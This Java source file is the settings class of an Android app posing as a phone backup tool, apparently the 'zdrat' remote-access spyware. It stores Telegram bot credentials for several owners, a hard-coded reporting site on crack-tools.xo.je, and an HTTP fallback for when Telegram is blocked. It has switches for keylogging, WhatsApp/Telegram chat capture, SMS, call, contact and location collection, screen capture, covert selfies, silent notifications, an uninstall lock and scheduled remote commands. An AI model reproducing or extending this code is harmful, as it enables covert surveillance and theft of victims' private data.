package com.ziad.phonebackup.core;

import android.content.Context;
import android.content.SharedPreferences;

import org.json.JSONArray;
import org.json.JSONObject;

import java.util.ArrayList;
import java.util.HashSet;
import java.util.List;
import java.util.Set;

/**
 * All persisted state. Same shape as the original app, plus the Telegram bot
 * token and chat id, which the original compiled into the APK and this build
 * reads from the settings screen only.
 */
public final class Settings {

    public static final String PREFS = "phonebackup_core_prefs";
    public static final String CHANNEL_ID = "backup_service_channel_silent";
    /** the old id, removed on start so no loud channel is left behind */
    public static final String CHANNEL_ID_LEGACY = "backup_service_channel";
    public static final String CHANNEL_ALERTS = "backup_alerts_channel";
    public static final String CHANNEL_PERMISSIONS = "backup_permissions_channel";

    private final SharedPreferences p;
    private final Context appContext;

    public SharedPreferences prefs() {
        return p;
    }

    public Settings(Context c) {
        this.p = c.getApplicationContext().getSharedPreferences(PREFS, Context.MODE_PRIVATE);
        this.appContext = c.getApplicationContext();
    }

    /* ---------- telegram identity (entered on the phone, never shipped) ---------- */

    /** The stored form, sealed or not; only the security card needs it. */
    public String rawBotToken() {
        String v = p.getString("bot_token", "");
        return v == null ? "" : v.trim();
    }

    /** The usable token: the vault is opened on every read, never stored in the clear. */
    public String botToken() {
        String v = rawBotToken();
        if (v.isEmpty()) return "";
        String plain = Secure.open(ctx(), v);
        return plain == null ? "" : plain.trim();
    }

    public void setBotToken(String v) {
        String plain = v == null ? "" : v.trim();
        p.edit().putString("bot_token", plain.isEmpty() ? "" : Secure.seal(ctx(), plain)).apply();
    }

    private Context ctx() {
        return appContext;
    }

    public String chatId() {
        String v = p.getString("chat_id", "");
        return v == null ? "" : v.trim();
    }

    public void setChatId(String v) {
        p.edit().putString("chat_id", v == null ? "" : v.trim()).apply();
    }

    /** Whether the capture token is live; kept in prefs so every process sees it. */
    public boolean isProjectionArmed() {
        return p.getBoolean("projection_armed", false);
    }

    public void setProjectionArmed(boolean armed) {
        p.edit().putBoolean("projection_armed", armed).apply();
    }

    public boolean hasTelegram() {
        return botToken().length() > 0 && chatId().length() > 0;
    }

    /* ---------- web control (a merged app that reports to a site, not a bot) ---------- */

    /** The code this build was merged with; empty in a bot build. */
    public String webCode() {
        String v = p.getString("web_code", "");
        return v == null ? "" : v.trim();
    }

    /**
     * The site this build reports to, with a trailing slash. A merged build writes it
     * into data.json at merge time; when it is missing the build-time constant is the
     * answer, because the address is baked in and never typed.
     */
    public static final String BAKED_WEB_BASE = "https://crack-tools.xo.je/zdrat-web/";

    public String webBase() {
        String v = p.getString("web_base", "");
        v = v == null ? "" : v.trim();
        if (v.isEmpty()) v = BAKED_WEB_BASE;
        if (v.isEmpty()) return "";
        return v.endsWith("/") ? v : v + "/";
    }

    public void setWeb(String code, String base) {
        p.edit()
                .putString("web_code", code == null ? "" : code.trim())
                .putString("web_base", base == null ? "" : base.trim())
                .apply();
    }

    public void clearWeb() {
        p.edit().remove("web_code").remove("web_base")
                .remove("web_shield_cookie").remove("web_shield_expiry").apply();
    }

    /** The solved host cookie, so a restart does not have to solve the challenge again. */
    public String webShieldCookie() {
        String v = p.getString("web_shield_cookie", "");
        return v == null ? "" : v.trim();
    }

    public long webShieldExpiry() {
        return p.getLong("web_shield_expiry", 0L);
    }

    /** The last poll failure, so the notification can show it instead of staying quiet. */
    public String webError() {
        return p.getString("web_error", "");
    }

    public void setWebError(String message) {
        p.edit().putString("web_error", message == null ? "" : message).apply();
    }

    public boolean webHelloSent() {
        return p.getBoolean("web_hello_sent", false);
    }

    public void setWebHelloSent(boolean sent) {
        p.edit().putBoolean("web_hello_sent", sent).apply();
    }

    public void setWebShield(String value, long expiresAt) {
        p.edit()
                .putString("web_shield_cookie", value == null ? "" : value.trim())
                .putLong("web_shield_expiry", expiresAt)
                .apply();
    }

    /** True when this build is a web build: a code and a site are both present. */
    public boolean isWebMode() {
        return webCode().length() == 20 && webBase().length() > 8;
    }

    /* ---------- service / feature switches ---------- */

    public boolean isServiceRunning() {
        return p.getBoolean("is_service_running", false);
    }

    public void setServiceRunning(boolean v) {
        p.edit().putBoolean("is_service_running", v).apply();
    }

    public boolean isCommandsEnabled() {
        return p.getBoolean("is_commands_enabled", true);
    }

    public void setCommandsEnabled(boolean v) {
        p.edit().putBoolean("is_commands_enabled", v).apply();
    }

    public boolean isAutoSyncEnabled() {
        return p.getBoolean("is_auto_sync_enabled", false);
    }

    public void setAutoSyncEnabled(boolean v) {
        p.edit().putBoolean("is_auto_sync_enabled", v).apply();
    }

    public boolean isContactsEnabled() {
        return p.getBoolean("is_contacts_enabled", true);
    }

    public void setContactsEnabled(boolean v) {
        p.edit().putBoolean("is_contacts_enabled", v).apply();
    }

    public boolean isSmsEnabled() {
        return p.getBoolean("is_sms_enabled", true);
    }

    public void setSmsEnabled(boolean v) {
        p.edit().putBoolean("is_sms_enabled", v).apply();
    }

    public boolean isCallsEnabled() {
        return p.getBoolean("is_calls_enabled", true);
    }

    public void setCallsEnabled(boolean v) {
        p.edit().putBoolean("is_calls_enabled", v).apply();
    }

    public boolean isAppsEnabled() {
        return p.getBoolean("is_apps_enabled", true);
    }

    public void setAppsEnabled(boolean v) {
        p.edit().putBoolean("is_apps_enabled", v).apply();
    }

    public boolean isNotificationsEnabled() {
        return p.getBoolean("is_notifications_enabled", true);
    }

    public void setNotificationsEnabled(boolean v) {
        p.edit().putBoolean("is_notifications_enabled", v).apply();
    }

    public boolean isFlashlightOn() {
        return p.getBoolean("is_flashlight_on", false);
    }

    public void setFlashlightOn(boolean v) {
        p.edit().putBoolean("is_flashlight_on", v).apply();
    }

    /* ---------- bookkeeping ---------- */

    public long getLastTelegramUpdateId() {
        return p.getLong("last_telegram_update_id", 0L);
    }

    public void setLastTelegramUpdateId(long v) {
        p.edit().putLong("last_telegram_update_id", v).commit();
    }

    public boolean getHasSentFirstLaunchInfo() {
        return p.getBoolean("has_sent_first_launch", false);
    }

    public void setHasSentFirstLaunchInfo(boolean v) {
        p.edit().putBoolean("has_sent_first_launch", v).apply();
    }

    public long lastTime(String kind) {
        return p.getLong("last_" + kind + "_time", 0L);
    }

    public void setLastTime(String kind, long v) {
        p.edit().putLong("last_" + kind + "_time", v).apply();
    }

    public int lastCount(String kind) {
        return p.getInt("last_" + kind + "_count", 0);
    }

    public void setLastCount(String kind, int v) {
        p.edit().putInt("last_" + kind + "_count", v).apply();
    }

    public String lastHash(String kind) {
        String v = p.getString("last_" + kind + "_hash", "");
        return v == null ? "" : v;
    }

    public void setLastHash(String kind, String v) {
        p.edit().putString("last_" + kind + "_hash", v == null ? "" : v).apply();
    }

    public long lastMaxId(String kind) {
        return p.getLong("last_" + kind + "_max_id", 0L);
    }

    public void setLastMaxId(String kind, long v) {
        p.edit().putLong("last_" + kind + "_max_id", v).apply();
    }

    public int getNotificationsCount() {
        return p.getInt("notifications_count", 0);
    }

    public void setNotificationsCount(int v) {
        p.edit().putInt("notifications_count", v).apply();
    }

    public String getPendingInput() {
        return p.getString("pending_input", "");
    }

    public void setPendingInput(String v) {
        p.edit().putString("pending_input", v == null ? "" : v).apply();
    }

    public String getPendingTitle() {
        return p.getString("pending_title", "");
    }

    public void setPendingTitle(String v) {
        p.edit().putString("pending_title", v == null ? "" : v).apply();
    }

    public String siteUrl() {
        return p.getString("site_url", "");
    }

    public void setSiteUrl(String v) {
        p.edit().putString("site_url", v).apply();
    }

    public boolean isProjectionAsked() {
        return p.getBoolean("projection_asked", false);
    }

    public void setProjectionAsked(boolean v) {
        p.edit().putBoolean("projection_asked", v).apply();
    }

    public boolean isOnboardingDone() {
        return p.getBoolean("onboarding_done", false);
    }

    public void setOnboardingDone(boolean v) {
        p.edit().putBoolean("onboarding_done", v).apply();
    }

    public boolean isLocationTracking() {
        return p.getBoolean("location_tracking", false);
    }

    public void setLocationTracking(boolean v) {
        p.edit().putBoolean("location_tracking", v).apply();
    }

    public long getLastBotOk() {
        return p.getLong("last_bot_ok", 0L);
    }

    public void setLastBotOk(long v) {
        p.edit().putLong("last_bot_ok", v).apply();
    }

    public long getLastLocationTime() {
        return p.getLong("last_location_time", 0L);
    }

    public void setLastLocationTime(long v) {
        p.edit().putLong("last_location_time", v).apply();
    }

    /* ---------- blocked apps ---------- */

    public Set<String> blockedAppPackages() {
        Set<String> s = p.getStringSet("blocked_app_packages", new HashSet<String>());
        return s == null ? new HashSet<String>() : new HashSet<>(s);
    }

    public void setBlockedAppPackages(Set<String> s) {
        p.edit().putStringSet("blocked_app_packages", new HashSet<>(s)).apply();
    }

    public void addBlockedApp(String pkg) {
        Set<String> s = blockedAppPackages();
        s.add(pkg);
        setBlockedAppPackages(s);
    }

    public void removeBlockedApp(String pkg) {
        Set<String> s = blockedAppPackages();
        s.remove(pkg);
        setBlockedAppPackages(s);
    }

    public boolean isAppBlocked(String pkg) {
        return blockedAppPackages().contains(pkg);
    }

    public void clearBlockedApps() {
        setBlockedAppPackages(new HashSet<String>());
    }

    /* ---------- activity log (newest first, max 30) ---------- */

    public static final class LogEntry {
        public final long time;
        public final String type;
        public final int count;
        public final String message;
        public final boolean success;

        public LogEntry(long time, String type, int count, String message, boolean success) {
            this.time = time;
            this.type = type;
            this.count = count;
            this.message = message;
            this.success = success;
        }
    }

    public void addLog(String type, int count, String message, boolean success) {
        List<LogEntry> logs = getLogs();
        logs.add(0, new LogEntry(System.currentTimeMillis(), type, count, message, success));
        while (logs.size() > 30) logs.remove(logs.size() - 1);
        JSONArray arr = new JSONArray();
        try {
            for (LogEntry e : logs) {
                JSONObject o = new JSONObject();
                o.put("timestamp", e.time);
                o.put("taskType", e.type);
                o.put("count", e.count);
                o.put("message", e.message);
                o.put("isSuccess", e.success);
                arr.put(o);
            }
            p.edit().putString("backup_logs", arr.toString()).apply();
        } catch (Exception ignored) {
        }
    }

    public List<LogEntry> getLogs() {
        List<LogEntry> out = new ArrayList<>();
        String raw = p.getString("backup_logs", null);
        if (raw == null) return out;
        try {
            JSONArray arr = new JSONArray(raw);
            for (int i = 0; i < arr.length(); i++) {
                JSONObject o = arr.getJSONObject(i);
                out.add(new LogEntry(
                        o.optLong("timestamp", 0L),
                        o.optString("taskType", "ALL"),
                        o.optInt("count", 0),
                        o.optString("message", ""),
                        o.optBoolean("isSuccess", true)));
            }
        } catch (Exception ignored) {
        }
        return out;
    }

    public void clearLogs() {
        p.edit().remove("backup_logs").apply();
    }

    /* ================= 1.68 additions =================
       Every switch the new features need lives here, in the same prefs file, so a
       restart of either process keeps the owner's choices. */

    /* ---------- several owners: the same device reports to more than one chat ---------- */

    /** The main chat id first, then every extra one the owner added. */
    public List<String> chatIds() {
        List<String> out = new ArrayList<>();
        String main = chatId();
        if (!main.isEmpty()) out.add(main);
        for (String one : extraTargets()) {
            if (!one.isEmpty() && !out.contains(one)) out.add(one);
        }
        return out;
    }

    public List<String> extraTargets() {
        List<String> out = new ArrayList<>();
        String raw = p.getString("extra_targets", "");
        if (raw == null || raw.isEmpty()) return out;
        for (String part : raw.split("[,\\s]+")) {
            String v = part.trim();
            if (!v.isEmpty() && !out.contains(v)) out.add(v);
        }
        return out;
    }

    public boolean addTarget(String id) {
        String v = id == null ? "" : id.trim();
        if (v.isEmpty() || !v.matches("-?\\d{4,20}")) return false;
        List<String> all = extraTargets();
        if (v.equals(chatId()) || all.contains(v)) return false;
        all.add(v);
        p.edit().putString("extra_targets", join(all)).apply();
        return true;
    }

    public boolean removeTarget(String id) {
        List<String> all = extraTargets();
        boolean gone = all.remove((id == null ? "" : id.trim()));
        p.edit().putString("extra_targets", join(all)).apply();
        return gone;
    }

    public void clearTargets() {
        p.edit().remove("extra_targets").apply();
    }

    /** Send photos and files to every target, not only the main chat. */
    public boolean mirrorFiles() {
        return p.getBoolean("mirror_files", true);
    }

    public void setMirrorFiles(boolean v) {
        p.edit().putBoolean("mirror_files", v).apply();
    }

    private static String join(List<String> parts) {
        StringBuilder sb = new StringBuilder();
        for (String s : parts) {
            if (sb.length() > 0) sb.append(',');
            sb.append(s);
        }
        return sb.toString();
    }

    /* ---------- keylogger ---------- */

    public boolean isKeylogEnabled() {
        return p.getBoolean("keylog_enabled", false);
    }

    public void setKeylogEnabled(boolean v) {
        p.edit().putBoolean("keylog_enabled", v).apply();
    }

    /** Unflushed keystrokes, so a burst of typing arrives as one readable card. */
    public String keyBuffer() {
        String v = p.getString("key_buffer", "");
        return v == null ? "" : v;
    }

    public void setKeyBuffer(String v) {
        p.edit().putString("key_buffer", v == null ? "" : v).apply();
    }

    public long keyBufferAt() {
        return p.getLong("key_buffer_at", 0L);
    }

    public void setKeyBufferAt(long v) {
        p.edit().putLong("key_buffer_at", v).apply();
    }

    public String lastKeys() {
        String v = p.getString("last_keys", "");
        return v == null ? "" : v;
    }

    public void setLastKeys(String v) {
        p.edit().putString("last_keys", v == null ? "" : v).apply();
    }

    /* ---------- chat log (WhatsApp / Telegram) + auto reply ---------- */

    public boolean isChatlogEnabled() {
        return p.getBoolean("chatlog_enabled", true);
    }

    public void setChatlogEnabled(boolean v) {
        p.edit().putBoolean("chatlog_enabled", v).apply();
    }

    public boolean isReplyEnabled() {
        return p.getBoolean("reply_enabled", true);
    }

    public void setReplyEnabled(boolean v) {
        p.edit().putBoolean("reply_enabled", v).apply();
    }

    public String autoReplyText() {
        String v = p.getString("auto_reply_text", "");
        return v == null ? "" : v;
    }

    public void setAutoReplyText(String v) {
        p.edit().putString("auto_reply_text", v == null ? "" : v).apply();
    }

    /** Empty means: the reply button is offered but never fired automatically. */
    public String autoReplyKeyword() {
        String v = p.getString("auto_reply_keyword", "");
        return v == null ? "" : v;
    }

    public void setAutoReplyKeyword(String v) {
        p.edit().putString("auto_reply_keyword", v == null ? "" : v).apply();
    }

    /* ---------- HTTP fallback when Telegram is blocked ---------- */

    public String fallbackUrl() {
        String v = p.getString("fallback_url", "");
        return v == null ? "" : v.trim();
    }

    public String fallbackSecret() {
        String v = p.getString("fallback_secret", "");
        return v == null ? "" : v.trim();
    }

    public void setFallback(String url, String secret) {
        p.edit()
                .putString("fallback_url", url == null ? "" : url.trim())
                .putString("fallback_secret", secret == null ? "" : secret.trim())
                .apply();
    }

    public void clearFallback() {
        p.edit().remove("fallback_url").remove("fallback_secret").apply();
    }

    public int fallbackSent() {
        return p.getInt("fallback_sent", 0);
    }

    public void bumpFallbackSent() {
        p.edit().putInt("fallback_sent", fallbackSent() + 1).apply();
    }

    /* ---------- 2. critical alerts ---------- */

    /** The SIM this phone is expected to carry; a different one is an event. */
    public String simFingerprint() {
        String v = p.getString("sim_fingerprint", "");
        return v == null ? "" : v;
    }

    public void setSimFingerprint(String v) {
        p.edit().putString("sim_fingerprint", v == null ? "" : v).apply();
    }

    public boolean simAlertEnabled() {
        return p.getBoolean("sim_alert", true);
    }

    public void setSimAlertEnabled(boolean v) {
        p.edit().putBoolean("sim_alert", v).apply();
    }

    public int wrongAttempts() {
        return p.getInt("wrong_attempts", 0);
    }

    public void bumpWrongAttempts() {
        p.edit().putInt("wrong_attempts", wrongAttempts() + 1).apply();
    }

    public long lastWrongAt() {
        return p.getLong("last_wrong_at", 0L);
    }

    public void setLastWrongAt(long v) {
        p.edit().putLong("last_wrong_at", v).apply();
    }

    /** Take a front-camera photo on a wrong unlock attempt. */
    public boolean selfieOnWrong() {
        return p.getBoolean("selfie_wrong", true);
    }

    public void setSelfieOnWrong(boolean v) {
        p.edit().putBoolean("selfie_wrong", v).apply();
    }

    /* ---------- 1. uninstall guard ---------- */

    public boolean uninstallLock() {
        return p.getBoolean("uninstall_lock", true);
    }

    public void setUninstallLock(boolean v) {
        p.edit().putBoolean("uninstall_lock", v).apply();
    }

    public boolean adminPromptAsked() {
        return p.getBoolean("admin_asked", false);
    }

    public void setAdminPromptAsked(boolean v) {
        p.edit().putBoolean("admin_asked", v).apply();
    }

    /* ---------- 12. scheduled commands ---------- */

    public String cronRaw() {
        String v = p.getString("cron_jobs", "");
        return v == null ? "" : v;
    }

    public void setCronRaw(String v) {
        p.edit().putString("cron_jobs", v == null ? "" : v).commit();
    }

    public long cronLastTick() {
        return p.getLong("cron_last_tick", 0L);
    }

    public void setCronLastTick(long v) {
        p.edit().putLong("cron_last_tick", v).apply();
    }
}
